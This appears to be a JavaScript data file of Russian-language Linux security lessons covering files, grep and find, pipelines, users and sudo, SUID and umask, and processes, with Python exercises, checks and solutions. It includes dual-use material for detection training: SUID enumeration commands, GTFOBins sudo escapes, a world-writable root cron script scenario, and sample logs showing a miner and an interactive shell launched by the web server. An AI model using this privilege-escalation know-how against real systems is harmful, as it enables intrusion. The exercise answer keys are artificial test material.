// Большой блок Linux: 13 уроков, у каждого есть упражнения в тренажёре (shell.js)
{const X=String.raw;LESSONS.push(
{id:'lx-files',t:'Linux: файлы и папки',demo:['d-shell'],goal:'Научитесь уверенно ходить по системе, создавать, копировать и удалять.',
s:'Файлы в Linux растут на одном большом дереве. Корень обозначают косой чертой /. От него отходят ветки-папки, а на них висят листья-файлы. Дисков C и D здесь нет.',
body:X`<h3>Главные ветки дерева</h3><ul><li><code>/home</code> — личные папки людей. Ваша обозначается знаком <code>~</code>.</li><li><code>/etc</code> — настройки всей системы, обычный текст.</li><li><code>/var/log</code> — журналы.</li><li><code>/tmp</code> — временное, писать может кто угодно. Поэтому сюда любят прятаться вирусы.</li><li><code>/usr/bin</code> — программы. <code>/root</code> — дом администратора.</li></ul>
<h3>Два вида адреса</h3><p><b>Полный путь</b> начинается с корня: <code>/etc/passwd</code>. Он работает отовсюду. <b>Относительный</b> считается от места, где вы стоите: <code>notes/todo.txt</code>. Точка <code>.</code> значит «здесь», две точки <code>..</code> — «папкой выше».</p>
<h3>Создать, копировать, удалить</h3><ul><li><code>mkdir work</code> — папка, <code>touch a.txt</code> — пустой файл.</li><li><code>cp что куда</code> — копия, <code>mv что куда</code> — переместить или переименовать.</li><li><code>rm файл</code> — удалить. <b>Корзины нет.</b> Папку удаляют с ключом <code>-r</code>.</li></ul>
<h3>Скрытые файлы</h3><p>Имя начинается с точки — файл скрыт. Это не защита, а просто порядок: <code>ls -a</code> покажет всё. Защитник всегда смотрит с <code>-a</code>.</p>
<h3>Шаблоны</h3><p><code>*</code> заменяет любые символы, <code>?</code> — ровно один. <code>ls *.txt</code> покажет все текстовые файлы.</p>`,
dig:X`<p>Вы стоите в <code>/home/student/notes</code>. Куда ведёт <code>../../oleg/.ssh</code>?</p><ol><li>Первые <code>..</code>: выходим в <code>/home/student</code>.</li><li>Вторые <code>..</code>: выходим в <code>/home</code>.</li><li><code>oleg</code>: заходим в <code>/home/oleg</code>.</li><li><code>.ssh</code>: скрытая папка с ключами. Итог: <code>/home/oleg/.ssh</code>.</li></ol><p>Точно так же злодей выбирается из папки сайта, если программа не проверяет путь.</p>`,
err:['Запустить rm -r, не посмотрев сначала через ls, что внутри.','Поставить лишний пробел: rm -r work / удалит не то, что вы хотели.','Забыть про большие и маленькие буквы: Readme.txt и readme.txt — разные файлы.'],
sum:['Всё растёт из корня /.','Точка — здесь, две точки — выше, ~ — дом.','rm удаляет навсегда.'],
ex:{q:'Разворачиваем относительные пути, как это делает Linux.',code:X`import posixpath

here = "/home/student/notes"
for p in ["todo.txt", "../photos", "../../oleg/.ssh", "/etc/passwd", "./../readme.txt"]:
    full = posixpath.normpath(posixpath.join(here, p))
    print(p.ljust(18), "->", full)`},
task:{q:'Напишите <code>hidden(paths)</code>: верните те пути, где хотя бы одна часть скрыта, то есть начинается с точки. Части <code>.</code> и <code>..</code> скрытыми не считаются.',
start:X`def hidden(paths):
    return []

print(hidden(["/tmp/.x/miner", "/etc/passwd", "../notes/.key"]))`,
check:X`assert hidden(["/tmp/.x/miner", "/etc/passwd", "../notes/.key"]) == ["/tmp/.x/miner", "../notes/.key"], "Скрыта может быть и папка внутри пути"
assert hidden(["../a", "./b"]) == [], "Точка и две точки — это не скрытые имена"
assert hidden(["a.txt"]) == [], "Точка в середине имени ничего не скрывает"`,
sol:X`def hidden(paths):
    return [p for p in paths
            if any(x.startswith(".") and x not in (".", "..") for x in p.split("/"))]

print(hidden(["/tmp/.x/miner", "/etc/passwd", "../notes/.key"]))`},
quiz:[['Где лежат настройки системы?',['/home','/etc','/tmp'],1,'Почти все настройки Linux — текстовые файлы в /etc.'],['Что значит две точки?',['Текущая папка','Папка выше','Корзина'],1,'Одна точка — текущая.'],['Как увидеть скрытые файлы?',['ls -l','ls -a','ls -h'],1,'a — от слова all, все.']],
hw:'Если у вас Windows, установите WSL: это настоящий Linux внутри Windows. Повторите там команды урока.',
ref:[['ls -la','Всё содержимое подробно, со скрытыми файлами'],['ls -lh','Размеры в понятном виде: 4K, 12M'],['cd - ','Вернуться в прошлую папку'],['cd ~ или cd','Домой'],['mkdir -p a/b/c','Создать сразу цепочку папок'],['cp -r папка копия','Скопировать папку целиком'],['mv старое новое','Переименовать'],['rm -ri папка','Удалить, спрашивая про каждый файл'],['ln -s цель ярлык','Символическая ссылка: ярлык на файл'],['tree -L 2','Нарисовать дерево папок на два уровня'],['du -sh папка','Сколько места занимает папка'],['df -h','Сколько места на дисках'],['file имя','Узнать настоящий тип файла'],['!','import posixpath'],['posixpath.normpath("/home/student/../oleg")','Свернуть путь',1],['posixpath.basename("/var/log/auth.log")','Только имя файла',1]]},

{id:'lx-text',t:'Linux: читаем и ищем',demo:['d-shell'],goal:'Найдёте нужную строку среди миллиона и нужный файл среди тысяч.',
s:'Журнал сервера толще любой книги. Читать его целиком никто не будет. Нужен помощник, который мгновенно находит страницы с нужным словом. Его зовут grep.',
body:X`<h3>Смотрим файл</h3><ul><li><code>cat</code> — весь сразу, для коротких.</li><li><code>less</code> — по страницам. Пробел — дальше, <code>/слово</code> — поиск, <code>q</code> — выход.</li><li><code>head -n 5</code> и <code>tail -n 5</code> — начало и конец.</li><li><code>tail -f</code> — следить за журналом вживую.</li></ul>
<h3>grep: найти строки</h3><p>Запись: <code>grep что где</code>. Полезные ключи:</p><ul><li><code>-i</code> не различать большие и маленькие буквы;</li><li><code>-v</code> показать строки, где слова <b>нет</b>;</li><li><code>-c</code> посчитать, <code>-n</code> показать номера строк;</li><li><code>-r</code> искать во всех файлах папки;</li><li><code>-o</code> вывести только найденный кусок, <code>-E</code> расширенные выражения;</li><li><code>-A 3</code> и <code>-B 3</code> — ещё три строки после или до.</li></ul>
<h3>find: найти файлы</h3><p>Запись: <code>find откуда условия</code>. Условия складываются:</p><ul><li><code>-name '*.php'</code> — по имени. Кавычки обязательны;</li><li><code>-type f</code> файлы, <code>-type d</code> папки;</li><li><code>-mtime -1</code> — изменённые за сутки;</li><li><code>-size +100M</code> — большие;</li><li><code>-user www-data</code> — чьи;</li><li><code>-perm -4000</code> — по правам.</li></ul>
<h3>Чем отличаются</h3><p><code>grep</code> смотрит <b>внутрь</b> файлов, <code>find</code> — на сами файлы: имя, размер, время, владельца.</p>`,
dig:X`<p>Сайт взломали прошлой ночью. Ищем, что изменилось.</p><ol><li><code>find /srv/www -type f -mtime -1</code> — файлы, изменённые за сутки. Нашёлся <code>upload/shell.php</code>.</li><li>В папке для картинок лежит программа. Очень подозрительно.</li><li><code>grep shell.php access.log</code> — кто его открывал? Адрес 203.0.113.9.</li><li><code>grep 203.0.113.9 access.log</code> — что ещё он делал? Видим загрузку файла. Вот и дыра.</li></ol>`,
err:['Забыть кавычки вокруг *.txt в find: звёздочку раскроет сама оболочка.','Искать точку в grep и забыть, что она значит «любой символ». Пишите \\.','Открыть огромный журнал через cat и утонуть.'],
sum:['less листает, head и tail показывают края.','grep ищет внутри файлов, find ищет сами файлы.','-v переворачивает поиск, -c считает.'],
ex:{q:'Пишем свой маленький grep с ключами -i, -v и -n.',code:X`import re

LOG = """Failed password for root
Accepted password for anna
failed password for oleg
Session closed"""

def grep(pattern, text, ignore=False, invert=False, number=False):
    flags = re.I if ignore else 0
    for i, line in enumerate(text.splitlines(), 1):
        if bool(re.search(pattern, line, flags)) != invert:
            print(f"{i}:{line}" if number else line)

print("grep Failed:");       grep("Failed", LOG)
print("\ngrep -in failed:"); grep("failed", LOG, ignore=True, number=True)
print("\ngrep -v password:"); grep("password", LOG, invert=True)`},
task:{q:'Напишите <code>tail_grep(text, word, n)</code>: верните последние <code>n</code> строк, в которых есть <code>word</code>, без учёта больших и маленьких букв. Как <code>grep -i word | tail -n</code>.',
start:X`def tail_grep(text, word, n):
    return text.splitlines()

print(tail_grep("Error 1\nok\nERROR 2\nerror 3", "error", 2))`,
check:X`assert tail_grep("Error 1\nok\nERROR 2\nerror 3", "error", 2) == ["ERROR 2", "error 3"], "Нужны две последние строки со словом error"
assert tail_grep("a\nb", "A", 5) == ["a"], "Если строк меньше n, верните все"
assert tail_grep("a", "z", 1) == [], "Совпадений нет"
assert tail_grep("a\na", "a", 0) == [], "При n = 0 список пустой"`,
sol:X`def tail_grep(text, word, n):
    found = [s for s in text.splitlines() if word.lower() in s.lower()]
    return found[-n:] if n else []

print(tail_grep("Error 1\nok\nERROR 2\nerror 3", "error", 2))`},
quiz:[['Как следить за журналом вживую?',['cat','tail -f','head'],1,'f — от follow, следовать.'],['Что делает grep -v?',['Подробный вывод','Показывает строки без совпадения','Показывает строки с номерами и версией'],1,'v — от invert, наоборот.'],['Нужно найти файлы, изменённые за сутки. Чем?',['grep','find','cat'],1,'find -mtime -1.']],
hw:'Найдите в своей системе пять самых больших файлов. Подсказка: find с ключом -size или команда du.',
ref:[['grep -rn "password" .','Искать во всех файлах с номерами строк'],['grep -c Failed auth.log','Посчитать совпадения'],['grep -E "root|admin" файл','Любое из двух слов'],['grep -A2 -B2 error файл','Показать соседние строки'],['grep -l слово *','Только имена файлов, где нашлось'],["find / -name '*.bak' 2>/dev/null",'Забытые копии, без сообщений об ошибках'],['find . -type f -mtime -1','Изменённые за последние сутки'],['find . -mmin -10','Изменённые за 10 минут'],['find . -size +100M','Файлы больше 100 МБ'],['find . -empty','Пустые файлы'],["find . -name '*.log' -exec grep -l error {} +",'Искать внутри найденных файлов'],['zgrep Failed auth.log.2.gz','Искать в сжатом журнале'],['wc -l файл','Сколько строк'],['diff старый новый','Чем отличаются два файла']]},

{id:'lx-pipe',t:'Linux: конвейеры',demo:['d-shell'],goal:'Соберёте из простых команд мощный анализатор одной строкой.',
s:'На заводе один станок режет, второй шлифует, третий красит. По отдельности они простые, а вместе делают машину. Знак | соединяет команды в такой конвейер.',
body:X`<h3>Знак |</h3><p>Вывод левой команды становится вводом правой. <code>cat журнал | grep Failed | wc -l</code> — прочитать, отобрать, посчитать.</p>
<h3>Куда уходит вывод</h3><ul><li><code>&gt; файл</code> — записать, <b>старое сотрётся</b>.</li><li><code>&gt;&gt; файл</code> — дописать в конец.</li><li><code>2&gt; ошибки.txt</code> — отдельно сообщения об ошибках.</li><li><code>2&gt;/dev/null</code> — выбросить ошибки. <code>/dev/null</code> — чёрная дыра.</li><li><code>tee файл</code> — и на экран, и в файл.</li></ul>
<h3>Станки для текста</h3><ul><li><code>cut -d: -f1</code> — вырезать столбец по разделителю.</li><li><code>awk '{print $1}'</code> — столбец по пробелам. Умеет условия: <code>awk '$3 == 404'</code>.</li><li><code>sort</code> — упорядочить, <code>-n</code> как числа, <code>-r</code> наоборот.</li><li><code>uniq -c</code> — сжать <b>соседние</b> повторы и посчитать. Поэтому перед ним всегда <code>sort</code>.</li><li><code>sed 's/что/на что/g'</code> — заменить.</li><li><code>tr a-z A-Z</code> — заменить символы.</li></ul>
<h3>Золотой конвейер защитника</h3><p><code>… | sort | uniq -c | sort -rn | head</code> — «кто встречается чаще всех». Запомните его: он нужен каждый день.</p>
<h3>Соединение команд</h3><p><code>a ; b</code> — по очереди. <code>a &amp;&amp; b</code> — b, только если a удалась. <code>a || b</code> — b, если a не удалась.</p>`,
dig:X`<p>Кто чаще всех получает ошибку 404 на сайте?</p><ol><li><code>awk '$4 == 404 {print $1}' access.log</code> — адреса из строк с 404.</li><li><code>| sort</code> — одинаковые встали рядом.</li><li><code>| uniq -c</code> — перед каждым адресом появилось число.</li><li><code>| sort -rn</code> — самые большие наверху.</li><li><code>| head -n 5</code> — первая пятёрка. Тот, кто собрал сотню 404, скорее всего ищет забытые файлы.</li></ol>`,
err:['Использовать uniq без sort: повторы, стоящие порознь, он не заметит.','Записать > в тот же файл, который читаете: он станет пустым.','Перепутать > и >> и стереть журнал.'],
sum:['Знак | соединяет команды.','sort | uniq -c | sort -rn — самые частые.','> стирает и пишет, >> дописывает.'],
ex:{q:'Тот же конвейер на Python, шаг за шагом.',code:X`LOG = """10.0.0.5 GET / 200
203.0.113.9 GET /admin 404
203.0.113.9 GET /.env 404
10.0.0.7 GET /old 404
203.0.113.9 GET /backup.zip 404"""

lines = LOG.splitlines()
step1 = [l.split()[0] for l in lines if l.split()[3] == "404"]   # awk
step2 = sorted(step1)                                            # sort
step3 = []                                                       # uniq -c
for ip in step2:
    if step3 and step3[-1][1] == ip:
        step3[-1][0] += 1
    else:
        step3.append([1, ip])
step4 = sorted(step3, reverse=True)                              # sort -rn

print("awk    ", step1)
print("sort   ", step2)
print("uniq -c", step3)
print("sort -r", step4)`},
task:{q:'Напишите <code>uniq(lines)</code>, которая работает как <code>uniq -c</code>: сжимает только <b>соседние</b> повторы и возвращает список пар (сколько, строка).',
start:X`def uniq(lines):
    return []

print(uniq(["a", "a", "b", "a"]))`,
check:X`assert [tuple(x) for x in uniq(["a", "a", "b", "a"])] == [(2, "a"), (1, "b"), (1, "a")], "Последняя a стоит отдельно, её нельзя складывать с первыми"
assert uniq([]) == [], "Пустой ввод"
assert [tuple(x) for x in uniq(["x"]*5)] == [(5, "x")], "Пять одинаковых подряд"`,
sol:X`from itertools import groupby

def uniq(lines):
    return [(len(list(g)), k) for k, g in groupby(lines)]

print(uniq(["a", "a", "b", "a"]))`},
quiz:[['Зачем sort перед uniq?',['Для красоты','uniq видит только соседние повторы','uniq умеет считать только числа по порядку'],1,'Без сортировки счёт будет неверным.'],['Что делает >> ?',['Стирает файл','Дописывает в конец','Сравнивает'],1,'Один знак > стирает.'],['Когда выполнится b в записи a && b?',['Всегда','Если a удалась','Если a не удалась'],1,'Для обратного есть ||.']],
hw:'Соберите конвейер, который покажет 10 команд, которые вы вводите чаще всего. Начните с history.',
ref:[["awk -F: '{print $1, $3}' /etc/passwd",'Имя и номер каждого пользователя'],["awk '$5 > 80' файл",'Строки, где пятый столбец больше 80'],["awk '{s += $1} END {print s}'",'Сумма первого столбца'],['sort -t: -k3 -n /etc/passwd','Сортировать по третьему столбцу'],['sort -u','Упорядочить и убрать повторы'],["sed -i 's/yes/no/' файл",'Заменить прямо в файле'],["sed -n '10,20p' файл",'Строки с 10 по 20'],["tr -d '\\r'",'Убрать концы строк от Windows'],['xargs','Передать строки как аргументы команды'],['команда | tee отчёт.txt','Показать и сохранить'],['команда > всё.txt 2>&1','Вывод и ошибки в один файл'],['paste, join, column -t','Склеить и выровнять столбцы'],['jq .user файл.json','Достать поле из JSON']]},

{id:'lx-users',t:'Linux: пользователи и sudo',demo:['d-shell'],goal:'Разберётесь, кто есть кто в системе, и найдёте лишнего администратора.',
s:'В большом доме у каждого свой ключ от своей комнаты. У управляющего есть ключ от всех дверей. Чем меньше таких ключей ходит по рукам, тем спокойнее дом.',
body:X`<h3>Кто живёт в системе</h3><p>Список лежит в <code>/etc/passwd</code>, по строке на человека, поля через двоеточие:</p><pre>oleg:x:1001:1001:Oleg:/home/oleg:/bin/bash</pre><ol><li>имя;</li><li>x — пароль хранится отдельно;</li><li><b>UID</b>, номер пользователя;</li><li>GID, номер главной группы;</li><li>описание;</li><li>домашняя папка;</li><li>оболочка, которая запустится при входе.</li></ol>
<p>Система смотрит <b>на номер</b>, а не на имя. UID 0 — это root, как бы его ни назвали. Две строки с нулём — почти наверняка взлом.</p>
<h3>Служебные пользователи</h3><p>Сайт работает от <code>www-data</code>, база — от <code>mysql</code>. Их оболочка <code>/usr/sbin/nologin</code>: войти под ними нельзя. Взломали сайт — злодей получит только права сайта.</p>
<h3>Где пароли</h3><p>В <code>/etc/shadow</code>, читать может только root. Там отпечатки. Начало говорит о способе: <code>$y$</code> — yescrypt, хорошо; <code>$6$</code> — SHA-512, терпимо; <code>$1$</code> — MD5, срочно менять. Знак <code>!</code> — вход по паролю закрыт.</p>
<h3>sudo</h3><p><code>sudo команда</code> выполняет одну команду от имени root и <b>записывает её в журнал</b>. Это лучше, чем постоянно сидеть под root. Кому что можно, написано в <code>/etc/sudoers</code>. Правят его только через <code>visudo</code>: он не даст сохранить ошибку.</p>
<h3>Опасные разрешения</h3><p><code>NOPASSWD: ALL</code> — root без пароля. Разрешение на один <code>vim</code> или <code>find</code> тоже опасно: они умеют запускать другие команды. Список таких программ собран на GTFOBins, и защитнику полезно его знать.</p>`,
dig:X`<p>Проверяем строку <code>helper:x:0:0::/tmp:/bin/bash</code>.</p><ol><li>Имя helper: никто в команде такого не создавал.</li><li>UID 0: это полный root под чужим именем.</li><li>Домашняя папка /tmp: у людей так не бывает.</li><li>Оболочка /bin/bash: войти можно.</li><li>Вывод: запасной вход взломщика. Блокируем, ищем, когда появился, и что он делал.</li></ol>`,
err:['Работать под root каждый день.','Править /etc/sudoers обычным редактором и запереть себя снаружи.','Удалить уволенного сотрудника, но забыть его ключи SSH и задания cron.'],
sum:['UID 0 — всегда root.','sudo на одну команду лучше постоянного root.','У служебных пользователей не должно быть входа.'],
ex:{q:'Проверка /etc/passwd: лишние администраторы и странные служебные записи.',code:X`PASSWD = """root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/bin/bash
student:x:1000:1000:Student:/home/student:/bin/bash
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
helper:x:0:0::/tmp:/bin/bash"""

for line in PASSWD.splitlines():
    name, _, uid, gid, about, home, shell = line.split(":")
    uid = int(uid)
    if uid == 0 and name != "root":
        print("ТРЕВОГА: второй root под именем", name)
    if 0 < uid < 1000 and not shell.endswith(("nologin", "false")):
        print("Проверить: служебный", name, "может войти:", shell)
    if home.startswith("/tmp"):
        print("Странно:", name, "живёт в", home)`},
task:{q:'Напишите <code>weak(shadow)</code>: по тексту <code>/etc/shadow</code> верните список имён с устаревшим отпечатком MD5 (второе поле начинается с <code>$1$</code>) или с пустым паролем (второе поле пустое).',
start:X`def weak(shadow):
    return []

print(weak("root:!:1::\noleg:$1$ab$cd:1::\nguest::1::"))`,
check:X`assert weak("root:!:1::\noleg:$1$ab$cd:1::\nguest::1::") == ["oleg", "guest"], "oleg хранит MD5, у guest пароля нет вообще"
assert weak("anna:$y$j9T$aa$bb:1::") == [], "yescrypt — современный способ"
assert weak("x:$6$a$1$:1::") == [], "Смотрите на начало поля, а не на середину"`,
sol:X`def weak(shadow):
    out = []
    for line in shadow.splitlines():
        name, pw = line.split(":")[:2]
        if pw == "" or pw.startswith("$1$"):
            out.append(name)
    return out

print(weak("root:!:1::\noleg:$1$ab$cd:1::\nguest::1::"))`},
quiz:[['Что означает UID 0?',['Гость','root','Удалённый пользователь'],1,'Имя при этом может быть любым.'],['Чем sudo лучше постоянного root?',['Команды через sudo выполняются быстрее и без ошибок','Права на одну команду и запись в журнал','Короче'],1,'Меньше случайного вреда, больше следов.'],['Оболочка nologin нужна',['администраторам','служебным пользователям','гостям Wi-Fi'],1,'Войти под такой записью нельзя.']],
hw:'На своём Linux выполните sudo -l и посмотрите, что вам разрешено. Проверьте, кто входит в группу sudo.',
ref:[['id, whoami, groups','Кто я и в каких группах'],['getent passwd oleg','Строка о пользователе'],['sudo adduser anna','Создать пользователя'],['sudo usermod -aG sudo anna','Добавить в группу. Без -a остальные группы пропадут'],['sudo passwd anna','Сменить пароль'],['sudo passwd -l oleg','Закрыть вход по паролю'],['sudo usermod -s /usr/sbin/nologin oleg','Запретить вход совсем'],['sudo deluser oleg','Удалить пользователя'],['sudo chage -l anna','Когда меняли пароль и до какого дня он годен'],['sudo -l','Что мне разрешено'],['sudo visudo','Безопасно править sudoers'],['su - anna','Стать другим пользователем'],['who, w, last','Кто в системе и кто входил'],['"helper:x:0:0".split(":")[2] == "0"','Проверка на второго root',1]]},

{id:'lx-special',t:'Linux: особые права',demo:['d-shell'],goal:'Поймёте SUID, sticky-бит и umask и найдёте опасные файлы.',
s:'Представьте кнопку, которая открывает сейф директора, кто бы её ни нажал. Иногда она нужна, но каждую такую кнопку надо знать наперечёт. В Linux такая кнопка называется SUID.',
body:X`<h3>SUID: права владельца</h3><p>Обычно программа работает с правами того, кто её запустил. С битом <b>SUID</b> — с правами <b>владельца файла</b>. Так <code>passwd</code> меняет закрытый <code>/etc/shadow</code>: он принадлежит root и помечен SUID. В <code>ls -l</code> вместо <code>x</code> стоит <code>s</code>: <code>-rwsr-xr-x</code>.</p><p>Если в такой программе есть ошибка или её подбросил злодей, любой человек станет root.</p>
<h3>SGID</h3><p>То же для группы. На папке SGID полезен: новые файлы получают группу папки, удобно для общей работы.</p>
<h3>Sticky-бит</h3><p>В <code>/tmp</code> пишут все. Чтобы люди не удаляли чужое, стоит <b>липкий бит</b>, буква <code>t</code> в конце: удалить файл может только его хозяин.</p>
<h3>Числом</h3><p>Особые права — четвёртая цифра спереди: 4 — SUID, 2 — SGID, 1 — sticky. <code>4755</code> — SUID и обычные 755. <code>1777</code> — права <code>/tmp</code>.</p>
<h3>umask</h3><p>Маска убирает права у новых файлов. Файл начинает с 666, папка с 777. При <code>umask 022</code> выйдет 644 и 755, при <code>umask 077</code> — 600 и 700, только для хозяина.</p>
<h3>Опасная тройка</h3><ul><li>Незнакомый файл с SUID.</li><li>Файл с правами 777.</li><li>Скрипт, который запускает root, а менять может любой: допишите туда строку — и root её выполнит.</li></ul>`,
dig:X`<p>Файл <code>-rwxrwxrwx root backup.sh</code>, и cron запускает его от root каждую ночь.</p><ol><li>Последняя тройка rwx: менять его может любой.</li><li>Злодей с правами гостя дописывает строку «сделай меня администратором».</li><li>В 3:00 root запускает скрипт вместе с этой строкой.</li><li>Исправление: <code>chmod 755</code>, владелец root. Теперь писать может только root.</li></ol>`,
err:['Лечить любую ошибку командой chmod 777.','Поставить SUID на скрипт или редактор.','Проверить сам файл, но забыть про папку: у кого есть права на папку, тот подменит файл.'],
sum:['SUID запускает программу с правами владельца.','Липкий бит в /tmp защищает чужие файлы.','То, что запускает root, должен менять только root.'],
ex:{q:'Расшифровываем права вместе с особыми битами.',code:X`import stat

files = {
    "/usr/bin/passwd": 0o104755,
    "/usr/local/bin/helper": 0o104755,
    "/usr/local/bin/backup.sh": 0o100777,
    "/tmp": 0o041777,
    "/home/anna/diary.txt": 0o100600,
}
known = {"/usr/bin/passwd", "/usr/bin/sudo"}

for name, mode in files.items():
    notes = []
    if mode & stat.S_ISUID and name not in known:
        notes.append("незнакомый SUID!")
    if mode & 0o002 and not mode & stat.S_ISVTX:
        notes.append("менять может любой!")
    print(stat.filemode(mode), name, *notes)`},
task:{q:'Напишите <code>after_umask(umask, folder)</code>: какие права получит новый файл (<code>folder=False</code>) или папка (<code>folder=True</code>). <code>umask</code> — строка вида <code>"022"</code>. Верните строку из трёх цифр. Файл начинает с 666, папка с 777, маска убирает биты.',
start:X`def after_umask(umask, folder):
    return "777"

print(after_umask("022", False), after_umask("022", True))`,
check:X`assert after_umask("022", False) == "644", "Файл при umask 022 получает 644"
assert after_umask("022", True) == "755", "Папка при umask 022 получает 755"
assert after_umask("077", False) == "600", "umask 077 оставляет права только хозяину"
assert after_umask("027", True) == "750", "Папка при 027 получает 750"
assert after_umask("033", False) == "644", "Маску не вычитают, а убирают биты: base & ~umask"
assert after_umask("777", True) == "000", "Не теряйте нули: нужно три цифры"`,
sol:X`def after_umask(umask, folder):
    base = 0o777 if folder else 0o666
    return format(base & ~int(umask, 8), "03o")

print(after_umask("022", False), after_umask("022", True))`},
quiz:[['Что значит буква s в -rwsr-xr-x?',['Файл секретный','Программа работает с правами владельца','Файл сжат, и при запуске его распаковывают'],1,'Это бит SUID.'],['Зачем липкий бит на /tmp?',['Ускоряет работу с большими файлами','Не даёт удалять чужие файлы','Скрывает файлы'],1,'Пишут все, удаляет только хозяин.'],['umask 077 создаёт файлы',['для всех','только для хозяина','для группы'],1,'666 без 077 — это 600.']],
hw:'Найдите в своём Linux все файлы с SUID. Для каждого выясните, зачем он ему.',
ref:[['find / -perm -4000 -type f 2>/dev/null','Все файлы с SUID'],['find / -perm -2000 2>/dev/null','Все с SGID'],['find / -perm -0002 -type f 2>/dev/null','Файлы, которые может менять любой'],['find / -nouser 2>/dev/null','Файлы без хозяина'],['chmod u-s файл','Снять SUID'],['chmod g+s папка','Общая группа для новых файлов'],['chmod +t папка','Липкий бит'],['umask 027','Новые файлы закрыты от посторонних'],['getcap -r / 2>/dev/null','Особые способности программ (capabilities)'],['setfacl -m u:anna:r файл','Дать права одному человеку'],['lsattr, chattr +i файл','Запретить менять файл даже root, пока метку не снимут'],['oct(0o666 & ~0o022)','Права нового файла при umask 022',1],['bool(0o4755 & 0o4000)','Есть ли SUID',1]]},

{id:'lx-proc',t:'Linux: процессы и службы',demo:['d-shell'],goal:'Увидите, что работает в системе, и остановите лишнее.',
s:'Компьютер похож на кухню ресторана: десятки поваров, и каждый занят своим. Шеф должен знать всех в лицо. Незнакомец у плиты — повод спросить, кто его впустил.',
body:X`<h3>Процесс</h3><p>Запущенная программа — это процесс. У него есть номер <b>PID</b>, хозяин и <b>родитель</b>, который его запустил. Самый первый, номер 1, запускает остальных. Обычно это <code>systemd</code>.</p>
<h3>Смотрим</h3><ul><li><code>ps aux</code> — снимок всех процессов: хозяин, номер, процессор, память, команда.</li><li><code>top</code> или <code>htop</code> — вживую, самые прожорливые сверху.</li><li><code>pstree -p</code> — дерево: кто кого запустил.</li></ul>
<h3>Останавливаем</h3><p><code>kill 1337</code> посылает вежливый сигнал TERM: «закончи и выйди». Не слушается — <code>kill -9</code>, сигнал KILL. После него программа ничего не успеет сохранить.</p>
<h3>Службы</h3><p>Программы, которые работают в фоне, ведёт systemd:</p><ul><li><code>systemctl status nginx</code> — жива ли;</li><li><code>start</code>, <code>stop</code>, <code>restart</code> — сейчас;</li><li><code>enable</code>, <code>disable</code> — запускать ли при включении;</li><li><code>journalctl -u nginx</code> — её журнал.</li></ul><p>Остановить и отключить — разные вещи: после <code>stop</code> без <code>disable</code> служба вернётся при перезагрузке.</p>
<h3>Что должно насторожить</h3><ul><li>Программа из <code>/tmp</code>, <code>/dev/shm</code> или скрытой папки.</li><li>Процессор занят на 100% неизвестно чем: возможно, майнер.</li><li>Веб-сервер запустил <code>bash</code>. Сайту командная строка не нужна.</li><li>Имя похоже на системное, но путь другой.</li></ul>
<h3>Папка /proc</h3><p>Про каждый процесс есть папка <code>/proc/PID</code>. <code>ls -l /proc/1337/exe</code> покажет настоящую программу, даже если её файл уже удалили.</p>`,
dig:X`<p>Сервер тормозит. Действуем.</p><ol><li><code>ps aux</code>: PID 1337, хозяин www-data, 97% процессора, <code>/tmp/.x/miner</code>.</li><li>Хозяин www-data — значит, вошли через сайт.</li><li>Сначала сохраняем улики: <code>cp /proc/1337/exe /root/улика</code>, копия и соединения.</li><li>Останавливаем: <code>kill 1337</code>.</li><li>Через минуту он вернулся! Значит, его кто-то запускает: смотрим cron и службы. Иначе можно убивать вечно.</li></ol>`,
err:['Начинать с kill -9, не попробовав обычный kill.','Убить вирус и не найти, кто его запускает.','Сделать stop и забыть disable.'],
sum:['У процесса есть номер, хозяин и родитель.','kill просит, kill -9 заставляет.','stop — сейчас, disable — навсегда.'],
ex:{q:'Ищем подозрительные процессы в выводе ps.',code:X`PS = """root      1  0  0.0 /sbin/init
root    511  1  0.2 nginx: master
www-data 512 511 0.4 nginx: worker
www-data 980 512 0.0 bash -i
www-data 1337 980 97.3 /tmp/.x/miner
student 900  1  0.0 -bash"""

procs = {}
for line in PS.splitlines():
    user, pid, parent, cpu, cmd = line.split(maxsplit=4)
    procs[pid] = (user, parent, float(cpu), cmd)

for pid, (user, parent, cpu, cmd) in procs.items():
    why = []
    if cmd.startswith(("/tmp/", "/dev/shm/")): why.append("запущен из временной папки")
    if cpu > 80: why.append("занял процессор")
    if "bash" in cmd and "nginx" in procs.get(parent, ("",)*4)[3]: why.append("сайт запустил командную строку")
    if why:
        chain, p = [], pid
        while p in procs:
            chain.append(procs[p][3]); p = procs[p][1]
        print(pid, "-", ", ".join(why))
        print("   цепочка:", " <- ".join(chain))`},
task:{q:'Напишите <code>children(procs, pid)</code>. <code>procs</code> — словарь: номер процесса → номер родителя. Верните отсортированный список <b>всех</b> потомков процесса <code>pid</code>: детей, внуков и дальше.',
start:X`def children(procs, pid):
    return []

print(children({2: 1, 3: 2, 4: 3, 5: 1}, 2))`,
check:X`assert children({2: 1, 3: 2, 4: 3, 5: 1}, 2) == [3, 4], "У 2 есть ребёнок 3 и внук 4"
assert children({2: 1, 3: 2, 4: 3, 5: 1}, 1) == [2, 3, 4, 5], "Первый процесс — предок всех"
assert children({2: 1}, 2) == [], "Потомков нет"`,
sol:X`def children(procs, pid):
    found, queue = [], [pid]
    while queue:
        parent = queue.pop()
        kids = [p for p, q in procs.items() if q == parent]
        found += kids
        queue += kids
    return sorted(found)

print(children({2: 1, 3: 2, 4: 3, 5: 1}, 2))`},
quiz:[['Что делает kill -9?',['Просит закончить','Останавливает немедленно','Перезапускает'],1,'Поэтому сначала пробуют без -9.'],['Процесс запущен из /tmp/.x. Это',['обычное дело','повод разобраться','обновление'],1,'Нормальные программы там не живут.'],['Как не дать службе запуститься при включении?',['stop','disable','status'],1,'stop действует только до перезагрузки.']],
hw:'Посмотрите в top или htop пять самых прожорливых программ. Для каждой ответьте, что это.',
ref:[['ps aux --sort=-%cpu | head','Самые прожорливые'],['ps -ef --forest','Процессы деревом'],['pgrep -a nginx','Найти процесс по имени'],['pkill имя','Остановить по имени'],['kill -STOP PID','Заморозить, сохранив улики'],['nice, renice','Важность процесса'],['команда &','Запустить в фоне'],['jobs, fg, bg','Фоновые задачи этой оболочки'],['Ctrl + C, Ctrl + Z','Прервать, приостановить'],['systemctl list-units --type=service','Все работающие службы'],['systemctl list-unit-files --state=enabled','Что запускается при включении'],['systemctl disable --now telnet','Остановить и отключить сразу'],['journalctl -u ssh --since today','Журнал службы за сегодня'],['lsof -p PID','Какие файлы открыл процесс'],['ls -l /proc/PID/exe','Настоящий файл программы']]},

